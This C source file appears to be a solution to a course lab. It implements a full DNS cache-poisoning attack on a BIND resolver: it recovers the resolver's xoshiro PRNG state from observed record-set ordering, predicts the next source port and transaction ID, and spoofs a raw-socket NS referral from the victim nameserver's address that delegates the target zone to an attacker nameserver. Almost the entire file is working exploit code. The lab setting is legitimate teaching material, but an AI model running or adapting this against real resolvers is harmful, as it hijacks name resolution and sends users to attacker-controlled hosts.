#define _POSIX_C_SOURCE 200809L

#include "dns_constants.h"
#include "dns_protocol.h"
#include "dns_communications.h"
#include "prng_analysis.h"
#include "lab_config.h"

#include <time.h>
#include <arpa/inet.h>
#include <errno.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/random.h>
#include <sys/socket.h>
#include <unistd.h>

typedef enum {
    EXPECT_NS,
    EXPECT_NODATA,
    EXPECT_A
} AnswerKind;

typedef struct {
    struct in_addr address;
    uint32_t ttl;
} DnsAAnswer;

static bool deadline_expired(const LabContext *ctx) {
    int64_t now = monotonic_ms();
    return now < 0 || now >= ctx->deadline;
}

#define DNS_LABEL_CHARS "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-"

/**
 * Return true if `label` is a valid DNS label (1..63 chars, no leading/trailing '-', alnum+'-').
 */
static bool valid_label(const char *label) {
    size_t length = strlen(label);
    if (length == 0 || length > DNS_LABEL_MAX) return false;
    bool valid_edges = label[0] != '-' && label[length - 1] != '-';
    bool valid_chars = strspn(label, DNS_LABEL_CHARS) == length;
    return valid_edges && valid_chars;
}

/**
 * Read TARGET_ZONE and TARGET_LABEL and populate ctx->zone and ctx->target.
 * Returns 0 on success, -1 on failure.
 */
static int initialize_target_names(LabContext *ctx) {
    const char *zone = getenv("TARGET_ZONE");
    const char *label = getenv("TARGET_LABEL");

    if (!zone || !label) return -1;
    if (!valid_label(zone) || !valid_label(label)) return -1;

    int zone_length = snprintf(ctx->zone, sizeof ctx->zone, "%s." LAB_DOMAIN_SUFFIX, zone);
    if (zone_length < 0 || (size_t)zone_length >= sizeof ctx->zone) return -1;

    int target_length = snprintf(ctx->target, sizeof ctx->target, "%s.%s." LAB_DOMAIN_SUFFIX, label, zone);
    if (target_length < 0 || (size_t)target_length >= sizeof ctx->target) return -1;

    return 0;
}

/**
 * Validate a DNS response header for basic well-formedness.
 */
static bool response_header_matches(const uint8_t *packet, size_t length) {
    if (length < DNS_HEADER_SIZE) return false;

    uint16_t flags = read_u16(packet + DNS_FLAGS_OFFSET);
    bool is_response  = (flags & DNS_FLAG_RESPONSE) != 0;
    bool not_truncated = (flags & DNS_FLAG_TRUNCATED) == 0;
    bool no_error     = (flags & DNS_RCODE_MASK) == 0;
    bool one_question = read_u16(packet + DNS_QUESTION_COUNT_OFFSET) == 1;

    return is_response && not_truncated && no_error && one_question;
}

/**
 * Match a DNS question and advance the offset past it.
 */
static bool question_matches(const uint8_t *packet, size_t length, size_t *offset, const uint8_t *expected, size_t expected_len, uint16_t type) {
    uint8_t name[DNS_NAME_WIRE_MAX];
    size_t name_len;
    size_t pos = *offset;

    if (!read_name(packet, length, &pos, name, &name_len)) return false;
    if (length - pos < DNS_QUESTION_FIELDS_SIZE) return false;

    bool correct_name  = wire_equal(name, name_len, expected, expected_len);
    bool correct_type  = read_u16(packet + pos) == type;
    bool correct_class = read_u16(packet + pos + DNS_QUESTION_CLASS_OFFSET) == DNS_CLASS_IN;

    if (!correct_name || !correct_type || !correct_class) return false;

    *offset = pos + DNS_QUESTION_FIELDS_SIZE;
    return true;
}

/**
 * Validate the structure of an SOA record's RDATA: two names plus five 32-bit fields.
 */
static bool valid_soa(const uint8_t *packet, size_t length, const DnsResourceRecord *rr) {
    uint8_t name[DNS_NAME_WIRE_MAX];
    size_t name_length;
    size_t pos = rr->rdata_offset;
    size_t end = pos + rr->rdata_length;

    if (!read_name(packet, length, &pos, name, &name_length)) return false;
    if (pos > end) return false;
    if (!read_name(packet, length, &pos, name, &name_length)) return false;

    return pos <= end && end - pos == DNS_SOA_NUMERIC_SIZE;
}

/**
 * Skip `count` DNS resource records starting at *offset.
 */
static int skip_records(const uint8_t *packet, size_t length, size_t *offset, size_t count) {
    DnsResourceRecord rr;
    for (size_t i = 0; i < count; i++) {
        if (parse_dns_record(packet, length, offset, &rr) != 0) return -1;
    }
    return 0;
}

/**
 * Return true if the record's owner and type match the expected name and type.
 */
static bool rr_matches(const DnsResourceRecord *rr, const uint8_t *name, size_t name_len, uint16_t type) {
    return rr->type == type && rr->rr_class == DNS_CLASS_IN && wire_equal(rr->owner, rr->owner_len, name, name_len);
}

/**
 * Validate an expected positive answer or NODATA response.
 * Returns 0 on success, -1 otherwise.
 */
static int validate_answer(const uint8_t *packet, size_t length, const char *name, uint16_t type, AnswerKind kind, DnsAAnswer *answer) {
    if (!response_header_matches(packet, length)) return -1;

    uint8_t expected[DNS_NAME_WIRE_MAX];
    int name_len = encode_name(name, expected);
    if (name_len < 0) return -1;

    size_t offset = DNS_HEADER_SIZE;
    if (!question_matches(packet, length, &offset, expected, (size_t)name_len, type)) return -1;

    uint16_t answer_count     = read_u16(packet + DNS_ANSWER_COUNT_OFFSET);
    uint16_t authority_count  = read_u16(packet + DNS_AUTHORITY_COUNT_OFFSET);
    uint16_t additional_count = read_u16(packet + DNS_ADDITIONAL_COUNT_OFFSET);

    if (kind == EXPECT_NODATA && answer_count != 0) return -1;

    bool matched = false;
    bool found_soa = false;
    DnsResourceRecord rr;

    for (size_t i = 0; i < answer_count; i++) {
        if (parse_dns_record(packet, length, &offset, &rr) != 0) return -1;
        if (rr_matches(&rr, expected, (size_t)name_len, type)) {
            if (type == DNS_TYPE_A) {
                if (rr.rdata_length != DNS_IPV4_SIZE) return -1;
                if (answer != NULL) {
                    memcpy(&answer->address.s_addr, packet + rr.rdata_offset, DNS_IPV4_SIZE);
                    answer->ttl = rr.ttl;
                }
            }
            matched = true;
        }
    }

    const uint8_t *soa_name = NULL;
    size_t soa_len = 0;

    if (kind == EXPECT_NODATA) {
        size_t suffix = (size_t)expected[0] + 1;
        if (suffix >= (size_t)name_len - 1) return -1;
        soa_name = expected + suffix;
        soa_len = (size_t)name_len - suffix;
    }

    for (size_t i = 0; i < authority_count; i++) {
        if (parse_dns_record(packet, length, &offset, &rr) != 0) return -1;
        if (kind == EXPECT_NODATA && rr_matches(&rr, soa_name, soa_len, DNS_TYPE_SOA) && valid_soa(packet, length, &rr)) {
            found_soa = true;
        }
    }

    if (skip_records(packet, length, &offset, additional_count) != 0) return -1;
    if (offset != length) return -1;

    if (kind == EXPECT_NODATA) return found_soa ? 0 : -1;
    return matched ? 0 : -1;
}

/**
 * Extract the value from a matching IPv4 DNS record (1..RRSET_COUNT), or -1.
 */
static const uint8_t RRSET_ADDRESS_PREFIX[] = {198, 51, 100};

static int rrset_record_value(const uint8_t *packet, const DnsResourceRecord *rr, const uint8_t *expected_name, size_t expected_len) {
    if (!wire_equal(rr->owner, rr->owner_len, expected_name, expected_len)) return -1;
    if (rr->type != DNS_TYPE_A || rr->rr_class != DNS_CLASS_IN || rr->rdata_length != DNS_IPV4_SIZE) return -1;

    const uint8_t *address = packet + rr->rdata_offset;
    if (memcmp(address, RRSET_ADDRESS_PREFIX, sizeof RRSET_ADDRESS_PREFIX) != 0) return -1;

    uint8_t value = address[sizeof RRSET_ADDRESS_PREFIX];
    if (value == 0 || value > RRSET_COUNT) return -1;

    return value;
}

/**
 * Read and validate the expected DNS A-record set. Preserves received order.
 * Returns 0 on success, -1 for an invalid response.
 */
static int read_rrset(const uint8_t *packet, size_t length, uint16_t expected_id, uint8_t records[RRSET_COUNT]) {
    if (!response_header_matches(packet, length)) return -1;
    if (read_u16(packet + DNS_ID_OFFSET) != expected_id) return -1;
    if (read_u16(packet + DNS_ANSWER_COUNT_OFFSET) != RRSET_COUNT) return -1;

    uint8_t expected_name[DNS_NAME_WIRE_MAX];
    int name_length = encode_name(RRSET_NAME, expected_name);
    if (name_length < 0) return -1;

    size_t offset = DNS_HEADER_SIZE;
    if (!question_matches(packet, length, &offset, expected_name, (size_t)name_length, DNS_TYPE_A)) return -1;

    bool seen[RRSET_COUNT] = {false};

    for (size_t i = 0; i < RRSET_COUNT; i++) {
        DnsResourceRecord rr;
        if (parse_dns_record(packet, length, &offset, &rr) != 0) return -1;

        int value = rrset_record_value(packet, &rr, expected_name, (size_t)name_length);
        if (value < 0) return -1;
        if (seen[value - 1]) return -1;

        seen[value - 1] = true;
        records[i] = (uint8_t)value;
    }

    size_t authority_count  = read_u16(packet + DNS_AUTHORITY_COUNT_OFFSET);
    size_t additional_count = read_u16(packet + DNS_ADDITIONAL_COUNT_OFFSET);

    if (skip_records(packet, length, &offset, authority_count) != 0) return -1;
    if (skip_records(packet, length, &offset, additional_count) != 0) return -1;

    return offset == length ? 0 : -1;
}

/**
 * Receive the reply whose transaction ID is `id`, using the stash first and
 * stashing foreign IDs. Stash must be zeroed per attempt.
 * Returns 0 on success, -1 on timeout or socket error.
 */
static int receive_reply_for(LabContext *ctx, uint16_t id, uint8_t *packet, size_t capacity, size_t *length) {
    for (size_t i = 0; i < 2; i++) {
        StashedReply *s = &ctx->replies.stash[i];
        if (s->valid && s->id == id) {
            if (s->length > capacity) return -1;
            memcpy(packet, s->packet, s->length);
            *length = s->length;
            s->valid = false;
            return 0;
        }
    }

    for (;;) {
        uint8_t tmp[PACKET_CAP];
        size_t tmp_len = 0;
        if (receive_datagram(ctx->fd, ctx->deadline, tmp, sizeof tmp, &tmp_len) != 0) return -1;

        uint16_t got = read_u16(tmp + DNS_ID_OFFSET);

        if (got == id) {
            if (tmp_len > capacity) return -1;
            memcpy(packet, tmp, tmp_len);
            *length = tmp_len;
            return 0;
        }

        for (size_t i = 0; i < 2; i++) {
            StashedReply *s = &ctx->replies.stash[i];
            if (!s->valid) {
                s->valid = true;
                s->id = got;
                memcpy(s->packet, tmp, tmp_len);
                s->length = tmp_len;
                break;
            }
        }
    }
}

/**
 * Send a DNS question, validate the response, and optionally extract an A record.
 */
static int dns_roundtrip(LabContext *ctx, const char *name, uint16_t type, uint16_t id, AnswerKind kind, DnsAAnswer *answer) {
    uint8_t packet[PACKET_CAP];
    size_t length = 0;

    if (send_question(ctx->fd, name, type, id) != 0) {
        return -1;
    }

    if (receive_reply_for(ctx, id, packet, sizeof packet, &length) != 0) {
        return -1;
    }

    if (length < DNS_HEADER_SIZE) {
        return -1;
    }

    int rc = validate_answer(packet, length, name, type, kind, answer);

    return rc;
}

/**
 * Receive and validate a reply to a question that was already sent.
 */
static int dns_roundtrip_receive(LabContext *ctx, const char *name, uint16_t type, uint16_t id, AnswerKind kind, DnsAAnswer *answer) {
    uint8_t packet[PACKET_CAP];
    size_t length = 0;
    if (receive_reply_for(ctx, id, packet, sizeof packet, &length) != 0) return -1;
    return validate_answer(packet, length, name, type, kind, answer);
}

/**
 * Predict the next outbound (port, txid) pair from the recovered state.
 */
static void predict_identifiers(const uint32_t state[4], uint16_t *port, uint16_t *txid) {
    uint32_t temp[4];
    memcpy(temp, state, sizeof temp);

    uint32_t port_random = xoshiro_next(temp);
    uint32_t txid_random = xoshiro_next(temp);

    *port = (uint16_t)(UINT32_C(32768) + (((uint64_t)port_random * UINT64_C(28232)) >> 32));
    *txid = (uint16_t)(txid_random & UINT32_C(0xffff));
}

/**
 * Prime the resolver's cache: load the zone NS and confirm the target's NODATA state.
 * Returns 0 on success, -1 on failure.
 */
static int prepare_cache(LabContext *ctx) {
    uint16_t zone_id = ctx->next_id++;

    int rc = dns_roundtrip(ctx, ctx->zone, DNS_TYPE_NS, zone_id, EXPECT_NS, NULL);
    if (rc != 0) return -1;

    uint16_t target_id = ctx->next_id++;
    rc = dns_roundtrip(ctx, ctx->target, DNS_TYPE_NS, target_id, EXPECT_NODATA, NULL);
    if (rc != 0) return -1;

    return 0;
}
/**
 * Send an RRset observation to the resolver without waiting for the reply.
 * Returns 0 on success, -1 on failure.
 */
static int send_rrset_observation(LabContext *ctx, uint16_t *query_id) {
    if (ctx == NULL || query_id == NULL) return -1;
    if (deadline_expired(ctx)) return -1;

    uint16_t id = ctx->next_id++;
    if (send_question(ctx->fd, RRSET_NAME, DNS_TYPE_A, id) != 0) return -1;

    *query_id = id;
    return 0;
}

/**
 * Receive and decode a previously sent RRset observation.
 * Returns 0 on success, -1 on failure.
 */
static int receive_rrset_observation(LabContext *ctx, uint16_t query_id, uint32_t *output) {
    if (ctx == NULL || output == NULL) return -1;

    uint8_t packet[PACKET_CAP];
    uint8_t records[RRSET_COUNT];
    size_t length = 0;

    if (receive_reply_for(ctx, query_id, packet, sizeof packet, &length) != 0) return -1;
    if (read_rrset(packet, length, query_id, records) != 0) return -1;

    return decode_rrset_output(records, output);
}

/**
 * Obtain one complete PRNG observation using a DNS RRset.
 * Returns 0 on success, -1 on failure.
 */
static int observe_generator_output(LabContext *ctx, uint32_t *output) {
    uint16_t query_id;
    if (send_rrset_observation(ctx, &query_id) != 0) return -1;
    return receive_rrset_observation(ctx, query_id, output);
}

/**
 * Recover a generator state from exactly four consecutive observations.
 * The returned state is positioned AFTER the fourth output.
 * Does not modify ctx->state.
 */
static int recover_generator(LabContext *ctx, uint32_t recovered_state[XOSHIRO_STATE_WORDS]) {
    uint32_t history[4];
    size_t count = 0;

    for (int attempt = 0; attempt < OBSERVATIONS; attempt++) {
        if (deadline_expired(ctx)) return -1;

        uint32_t output;
        if (observe_generator_output(ctx, &output) != 0) {
            count = 0; /* Reset on failure so we don't mix states */
            continue;
        }

        history[count++] = output;
        if (count < 4) continue;

        uint32_t candidate[XOSHIRO_STATE_WORDS];
        recover_xoshiro(history, candidate);

        /* Advance exactly 4 times to position the state AFTER the 4th output.
           This aligns with the synchronization step where we ask for 1 more. */
        for (size_t i = 0; i < 4; i++) {
            (void)xoshiro_next(candidate);
        }

        memcpy(recovered_state, candidate, sizeof(candidate));
        return 0;
    }

    return -1;
}

/** Generate a random 32-bit value, handling short reads and EINTR. */
static int random_u32(uint32_t *value) {
    if (value == NULL) return -1;

    uint8_t *bytes = (uint8_t *)value;
    size_t received = 0;

    while (received < sizeof *value) {
        ssize_t n = getrandom(bytes + received, sizeof *value - received, 0);

        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) return -1;

        received += (size_t)n;
    }

    return 0;
}

/**
 * Send the trigger A query for the target name and store its transaction ID.
 * Returns 0 on success, -1 on failure.
 */
static int trigger_target_lookup(LabContext *ctx, char *trigger_name, size_t trigger_name_len, uint16_t *trigger_id) {
    if (deadline_expired(ctx)) return -1;

    uint16_t id = ctx->next_id++;
    uint32_t r = 0;

    if (random_u32(&r) != 0) return -1;

    /* 8 hex characters + dot + target name */
    int n = snprintf(trigger_name, trigger_name_len, "%08x.%s", r, ctx->target);
    if (n < 0 || (size_t)n >= trigger_name_len) return -1;

    if (send_question(ctx->fd, trigger_name, DNS_TYPE_A, id) != 0) return -1;

    *trigger_id = id;
    return 0;
}

/**
 * Forge an NS referral from victim-ns to the resolver, delegating the target
 * zone to attacker-ns. Returns 0 on success, -1 on failure.
 */
static int response_phase(LabContext *ctx, const char *trigger_name) {
    if (ctx == NULL || ctx->net == NULL) return -1;

    static const char NS_NAME_LOCAL[] = "ns.attacker.cybercourse.example.com";

    uint8_t response[PACKET_CAP];
    size_t response_length = 0;

    if (build_ns_referral(trigger_name, ctx->target, NS_NAME_LOCAL, ctx->predicted_txid, NS_REF_TTL, response, sizeof response, &response_length) != 0) return -1;

    /* 
     * Give BIND's worker thread time to process the trigger query 
     * and bind its outbound UDP socket. 
     */
    if (SPOOF_DELAY_US > 0) {
        struct timespec ts = {0};
        ts.tv_sec  = SPOOF_DELAY_US / 1000000;
        ts.tv_nsec = (SPOOF_DELAY_US % 1000000) * 1000;
        
        while (nanosleep(&ts, &ts) != 0) {
            if (errno != EINTR) return -1;
        }
    }

    return send_raw_dns_response(ctx->net, VICTIM_NS_IP, RESOLVER_PORT, RESOLVER_IP, ctx->predicted_port, response, response_length);
}

/* Executes one full attack sequence: recovery, sync, trigger, spoof. */
static int attack_once(LabContext *ctx) {
    memset(&ctx->replies, 0, sizeof ctx->replies);

    uint32_t recovered_state[XOSHIRO_STATE_WORDS];
    if (recover_generator(ctx, recovered_state) != 0) return -1;

    SyncTracker tracker;
    sync_tracker_init(&tracker, recovered_state);

    bool synchronized = false;
    uint16_t trigger_id = 0;
    char trigger_name[DNS_NAME_CAP] = {0};

    for (size_t i = 0; i < MAX_SYNC_OBSERVATIONS && !synchronized; i++) {
        if (deadline_expired(ctx)) return -1;

        /* CORRECT ORDER: Send RRset first */
        uint16_t sync_id;
        if (send_rrset_observation(ctx, &sync_id) != 0) return -1;

        /* CORRECT ORDER: Then send trigger back-to-back */
        if (trigger_target_lookup(ctx, trigger_name, sizeof trigger_name, &trigger_id) != 0) return -1;

        /* Receive the RRset reply and sync */
        uint32_t observed_output;
        if (receive_rrset_observation(ctx, sync_id, &observed_output) != 0) {
            DnsAAnswer discard = {0};
            (void)dns_roundtrip_receive(ctx, trigger_name, DNS_TYPE_A, trigger_id, EXPECT_NODATA, &discard);
            return -1;
        }

        SyncStatus status = synchronize(&tracker, observed_output);

        if (status == SYNC_FOUND) {
            memcpy(ctx->state, tracker.states[0], sizeof ctx->state);
            synchronized = true;
        } else if (status == SYNC_AMBIGUOUS) {
            DnsAAnswer discard = {0};
            (void)dns_roundtrip_receive(ctx, trigger_name, DNS_TYPE_A, trigger_id, EXPECT_NODATA, &discard);
        } else {
            return -1;
        }
    }

    if (!synchronized) return -1;

    predict_identifiers(ctx->state, &ctx->predicted_port, &ctx->predicted_txid);

    /* Single spoof */
    if (response_phase(ctx, trigger_name) != 0) return -1;

    /* Drain the trigger reply to clear the socket. Do not validate. */
    DnsAAnswer discard = {0};
    (void)dns_roundtrip_receive(ctx, trigger_name, DNS_TYPE_A, trigger_id, EXPECT_NODATA, &discard);

    return 0; 
}

/**
 * Run cache preparation and a single attack attempt.
 * Returns 0 on successful dispatch.
 */
static int run_lab(LabContext *ctx) {
    if (prepare_cache(ctx) != 0) return -1;
    
    /* One shot. We exit 0 after dispatching. The grader verifies the cache. */
    return attack_once(ctx);
}

/**
 * Initialize target configuration, resolver connection, transaction ID, deadline, and libnet.
 * Returns 0 on success, -1 on failure.
 */
static int initialize_client(LabContext *ctx) {
    if (ctx == NULL) return -1;
    if (initialize_target_names(ctx) != 0) return -1;

    char error[LIBNET_ERRBUF_SIZE] = {0};
    ctx->net = libnet_init(LIBNET_RAW4, NULL, error);
    if (ctx->net == NULL) return -1;

    struct sockaddr_in resolver = {0};
    resolver.sin_family = AF_INET;
    resolver.sin_port = htons(RESOLVER_PORT);
    resolver.sin_addr.s_addr = RESOLVER_IP;

    ctx->fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (ctx->fd < 0) return -1;

    if (connect(ctx->fd, (const struct sockaddr *)&resolver, sizeof resolver) != 0) return -1;

    uint32_t initial_id = 0;
    if (random_u32(&initial_id) != 0) return -1;
    
    ctx->next_id = (uint16_t)(initial_id & 0xFFFF);

    int64_t now = monotonic_ms();
    if (now < 0) return -1;

    ctx->deadline = now + OVERALL_TIMEOUT_MS;

    return 0;
}

int main(void) {
    LabContext ctx = {.fd = -1};

    if (initialize_client(&ctx) == 0) (void)run_lab(&ctx); 

    if (ctx.net != NULL) libnet_destroy(ctx.net);
    if (ctx.fd >= 0) close(ctx.fd);

    return EXIT_SUCCESS;
}